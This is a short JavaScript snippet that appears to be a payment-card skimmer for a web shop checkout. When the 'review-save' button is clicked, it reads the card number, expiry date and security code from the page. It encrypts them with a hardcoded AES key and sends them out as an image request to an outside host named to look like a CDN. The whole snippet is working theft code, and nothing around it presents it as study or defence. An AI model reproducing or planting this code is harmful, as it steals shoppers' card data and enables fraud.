async function lock(o) {
  const raw = Uint8Array.from('3d8a1fb20c4e5d67', (c) => c.charCodeAt(0));
  const k = await crypto.subtle.importKey('raw', raw, { name: 'AES-GCM' }, false, ['encrypt']);
  const iv = crypto.getRandomValues(new Uint8Array(12));
  const out = new Uint8Array(await crypto.subtle.encrypt({ name: 'AES-GCM', iv }, k, new TextEncoder().encode(JSON.stringify(o))));
  return btoa(String.fromCharCode(...iv, ...out));
}
document.querySelector('button[data-role="review-save"]').onclick = async () => {
  const q = (s) => document.querySelector(s).value;
  const pic = document.createElement('img');
  pic.src = 'https://brandedcdnhub.com/i.png?v=' + encodeURIComponent(await lock({ pan: q('#payment_cc_number'), exp: q('#payment_expiration'), cid: q('#payment_cc_cid') }));
};
